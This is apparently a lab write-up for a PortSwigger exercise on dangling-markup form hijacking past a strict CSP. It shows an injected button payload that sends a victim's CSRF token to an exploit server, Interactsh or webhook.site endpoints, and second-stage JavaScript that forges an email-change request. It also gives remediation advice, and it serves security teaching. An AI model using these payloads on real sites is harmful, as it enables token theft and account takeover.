# Reflected XSS Protected by Very Strict CSP with Dangling Markup Attack  

**Difficulty:** Practitioner  
**Vulnerability Class:** Reflected HTML Injection, Form Hijacking, CSRF Token Exfiltration  
**Platform:** PortSwigger Web Security Academy  
**Status:** Solved

---

## 1. Vulnerability Overview

This lab demonstrates how an attacker can abuse reflected HTML injection and insecure Content Security Policy (CSP) configuration to hijack an existing HTML form and exfiltrate a victim's CSRF token.

The application implements a strict CSP that prevents loading external scripts and subresources. However, the policy does not define a `form-action` directive.

This creates an opportunity to override the original form submission destination using the HTML `formaction` attribute.

The attack consists of the following techniques:

- Bypassing client-side email validation.
- Injecting HTML into a reflected email parameter.
- Hijacking an existing HTML form.
- Overriding the form submission method from POST to GET.
- Exfiltrating the CSRF token through an external request.
- Using the captured token to authorize an email-change request.

**Security impact:** An attacker can potentially perform unauthorized account modifications in the context of a victim's authenticated session.

## 2. Source & Sink Identification

### Source

The vulnerable source is the `email` query parameter:

```http
GET /my-account?email=test HTTP/1.1
```

The application takes the supplied parameter and reflects it into the email input's HTML attribute.

### Sink

The vulnerable HTML context is the `value` attribute of the email input:

```html
<input required type="email" name="email" value="test">
```

The application does not safely encode this particular reflection for the HTML attribute context.

An attacker can terminate the existing attribute and inject additional HTML elements.

### Important distinction

The email-change form also contains a hidden CSRF token:

```html
<input type="hidden" name="csrf" value="CSRF_TOKEN">
```

This hidden field becomes important because the injected button can hijack the form and redirect its submission to an external endpoint.

## 3. Vulnerable Code Analysis

### 3.1 Client-side validation

Initially, the email input uses:

```html
<input type="email" name="email">
```

The browser validates the input format before allowing form submission.

For testing, the input type was changed through browser DevTools:

```html
<input type="text" name="email">
```

This bypasses browser-side email format validation.

However, changing the input type does not bypass server-side validation. It only changes client-side behavior.

### 3.2 Reflected HTML injection

The application reflects the `email` query parameter inside an HTML attribute.

The following payload was used:

```html
foo@bar"><button>Click me</button>
```

The payload works by:

1. `foo@bar` — provides an email-like value.
2. `"` — closes the existing HTML attribute.
3. `>` — closes the existing input element.
4. `<button>` — creates a new HTML button.
5. `Click me` — provides the visible button text.

The resulting HTML becomes:

```html
<input name="email" value="foo@bar">
<button>Click me</button>
```

This confirms that HTML injection is possible.

### 3.3 Existing form structure

The original form looks like:

```html
<form
  action="/my-account/change-email"
  method="POST">

  <input type="email" name="email">

  <input
    type="hidden"
    name="csrf"
    value="CSRF_TOKEN">

  <button type="submit">
    Update email
  </button>

</form>
```

The injected button is interpreted as part of the existing form.

This allows the attacker to override the form's submission behavior without modifying the original form.

## 4. Proof of Concept (PoC)

### Step 1: Inject a form-hijacking button

The following payload was used:

```html
foo@bar"><button
formaction="https://EXPLOIT-SERVER/exploit"
formmethod="get">Click me</button>
```

### Step 2: Override the form destination

The `formaction` attribute overrides the original form action.

Original destination:

```text
/my-account/change-email
```

Modified destination:

```text
https://EXPLOIT-SERVER/exploit
```

### Step 3: Override the HTTP method

The original form uses:

```html
method="POST"
```

The injected button uses:

```html
formmethod="get"
```

When the victim clicks the injected button, the browser submits the existing form using GET instead of POST.

Because the form contains a hidden CSRF input, its value is included in the query string.

Example resulting request:

```http
GET /exploit?email=foo%40bar&csrf=CSRF_TOKEN HTTP/1.1
Host: exploit-server.net
```

The external endpoint now receives the CSRF token.

### Step 4: Extract the CSRF token

The exploit server receives the GET request and serves a JavaScript page.

The script reads the token from the current URL:

```javascript
const url = new URL(location);
const csrf = url.searchParams.get('csrf');
```

The token is then stored in a variable.

### Step 5: Create a new POST request

The script dynamically creates a new form:

```javascript
const form = document.createElement('form');

const email = document.createElement('input');
email.name = 'email';
email.value = 'hacker@evil-user.net';

const token = document.createElement('input');
token.name = 'csrf';
token.value = csrf;
```

The new form is configured:

```javascript
form.method = 'POST';

form.action =
  'https://LAB-ID.web-security-academy.net/my-account/change-email';
```

Finally:

```javascript
form.append(email);
form.append(token);

document.body.append(form);

form.submit();
```

The browser sends the new POST request to the original application.

The request contains:

```http
POST /my-account/change-email HTTP/1.1

email=hacker%40evil-user.net&csrf=CSRF_TOKEN
```

The application accepts the valid CSRF token and processes the email-change request.

## 5. Payload Breakdown

| Payload component | Purpose |
|---|---|
| `foo@bar` | Provides a valid-looking email value |
| `"` | Escapes the existing HTML attribute |
| `>` | Terminates the input element |
| `<button>` | Creates an attacker-controlled button |
| `formaction` | Overrides the original form destination |
| `formmethod="get"` | Changes the submission method |
| `Click me` | Encourages the simulated victim to interact |
| `URL(location)` | Parses the current URL |
| `searchParams.get('csrf')` | Extracts the CSRF token |
| `form.submit()` | Submits the newly created form |

### Why was JavaScript necessary?

The initial form hijacking stage did not require JavaScript execution on the vulnerable application.

The JavaScript ran on the external exploit-server origin after the browser navigated there.

This distinction is important because the CSP applied to the vulnerable application's response does not automatically become the CSP of the external exploit-server response.

## 6. Attack Flow

```text
Attacker identifies reflected email parameter
                  |
                  v
       Injects HTML button
                  |
                  v
       Victim clicks "Click me"
                  |
                  v
       Original form is hijacked
                  |
                  v
       POST overridden with GET
                  |
                  v
       CSRF token sent to external endpoint
                  |
                  v
       External JavaScript extracts token
                  |
                  v
       Creates a new POST form
                  |
                  v
       Submits email-change request
                  |
                  v
       Victim's email is modified
```

## 7. Impact

If a similar vulnerability exists in a real application, potential impacts include:

- Unauthorized modification of account information.
- CSRF token disclosure.
- Account takeover opportunities, depending on account recovery and verification mechanisms.
- Abuse of authenticated actions through form hijacking.
- Exposure of sensitive form data to external destinations.

The actual impact depends on the application's authentication, CSRF protection, session-cookie configuration, and available account-management functionality.

## 8. Remediation

### 8.1 Context-aware output encoding

Always encode untrusted input before inserting it into HTML.

For HTML attribute values, use appropriate attribute-context encoding.

### 8.2 Avoid reflecting untrusted input into HTML attributes

Use safe templating mechanisms and avoid constructing HTML through string concatenation.

### 8.3 Implement a restrictive form-action directive

Add the following directive to the CSP:

```http
Content-Security-Policy:
default-src 'self';
script-src 'self';
img-src 'self';
object-src 'none';
base-uri 'none';
form-action 'self';
```

The `form-action 'self'` directive prevents forms from submitting to external origins.

**Important:** `form-action` does not inherit its restriction from `default-src`. It must be explicitly configured.

### 8.4 Implement server-side validation

Never rely exclusively on browser-side validation.

The server must independently validate submitted email addresses and other user-controlled values.

### 8.5 Strengthen CSRF protection

Use appropriate CSRF tokens, validate their association with the authenticated session, and configure session cookies securely.

## 9. Key Learning Points

1. Client-side validation can be modified through browser DevTools.
2. HTML attribute breakout can allow additional elements to be injected.
3. An injected button can override the original form's action.
4. `formaction` changes where a form submits.
5. `formmethod` changes how a form submits.
6. GET requests can expose form fields in the URL.
7. Hidden inputs are not secret from the browser or from HTML form serialization.
8. CSP must be evaluated as a collection of separate directives.
9. `default-src 'self'` does not replace `form-action 'self'`.
10. JavaScript executing on an external page can use data delivered to that page in the URL.

## 10. Real-World Testing: OAST, VPS and Webhook.site

The PortSwigger lab provides its own exploit server. In real authorized security testing, an external interaction endpoint may be needed to verify that data reaches an attacker-controlled destination.

Three useful options are:

- Interactsh / OmniOAST
- A personally controlled VPS
- Webhook.site

### 10.1 Interactsh / OmniOAST

Interactsh is useful for detecting out-of-band HTTP and DNS interactions.

For this type of test:

1. Start your OAST client.
2. Generate a unique interaction URL.
3. Use that URL as the external form destination in an authorized test.
4. Trigger the form submission.
5. Check the interaction log for the incoming request.
6. Inspect the request path and query parameters to verify what data was transmitted.

Example destination:

```html
<button
  formaction="https://UNIQUE-ID.oast-domain.example/"
  formmethod="get">
  Click me
</button>
```

The actual hostname must come from your running OAST client.

**Important limitation:** An OAST callback service is primarily designed to capture interactions. Receiving a GET request does not automatically mean it can serve the custom JavaScript needed for the second stage of this lab.

For a complete two-stage workflow, you need an endpoint that can both receive the request and return a controlled HTML response.

Self-hosted Interactsh supports configurable HTTP responses and file hosting, but these capabilities must be configured explicitly.

### 10.2 Webhook.site

Webhook.site is useful for capturing HTTP requests and inspecting their parameters.

Workflow:

1. Open Webhook.site.
2. Generate a unique webhook URL.
3. Copy the actual request URL, not the dashboard URL.
4. Use it as the form submission destination in an authorized test.
5. Trigger the button.
6. Inspect the captured request.

Example:

```html
<button
  formaction="https://webhook.site/YOUR-TOKEN-ID"
  formmethod="get">
  Click me
</button>
```

The request should appear in the Webhook.site dashboard.

You can inspect:

- HTTP method
- Request URL
- Query parameters
- Headers
- Request body, if applicable

**Important limitation:** Webhook.site is primarily a request-capture service. It returns a configured default response. It also supports changing that response through its settings.

For a second-stage workflow, the response must actually serve the intended HTML/JavaScript with an appropriate content type. Do not assume that simply creating a webhook URL makes it equivalent to the PortSwigger exploit server.

### 10.3 Using your own VPS

A VPS provides more control over the complete workflow.

You can configure an HTTPS endpoint that:

1. Receives the external GET request.
2. Records the incoming test data.
3. Returns a controlled HTML response.
4. Runs a second-stage script in an authorized test environment.

Unlike a basic OAST listener, a VPS can host both the request collector and the response page.

For this lab-style scenario, the architecture would look like:

```text
Vulnerable application
        |
        | Form submission
        v
Your VPS / HTTPS endpoint
        |
        +---- Request logging
        |
        +---- Controlled HTML response
                    |
                    v
             Second-stage logic
```

Use a dedicated hostname, HTTPS, and an isolated test environment. Avoid exposing an unrestricted callback server to the public internet.

### 10.4 Which tool should you use?

| Tool | Capture HTTP request | Custom response | Best use |
|---|---|---|---|
| Interactsh | Yes | Configurable on self-hosted setups | OAST detection |
| Webhook.site | Yes | Configurable default response | Quick HTTP evidence |
| Personal VPS | Yes | Full control | Custom multi-stage testing |

### 10.5 Important real-world testing distinction

There are two different objectives:

**Objective A — Prove data exfiltration**

You only need to demonstrate that the browser sends controlled data to your external endpoint.

An OAST listener or Webhook.site can provide useful evidence.

**Objective B — Demonstrate the complete attack chain**

You need both:
- An endpoint that receives the request.
- An endpoint that returns the required second-stage content.

A basic OAST callback alone is not necessarily sufficient.

Only perform token-handling and account-modification tests on applications and accounts explicitly authorized for testing. Prefer a test account and a non-sensitive proof value.

---

## References

- PortSwigger — Content Security Policy
- PortSwigger — Dangling Markup Injection
- PortSwigger — Reflected XSS
- ProjectDiscovery — Interactsh
- Webhook.site — Documentation
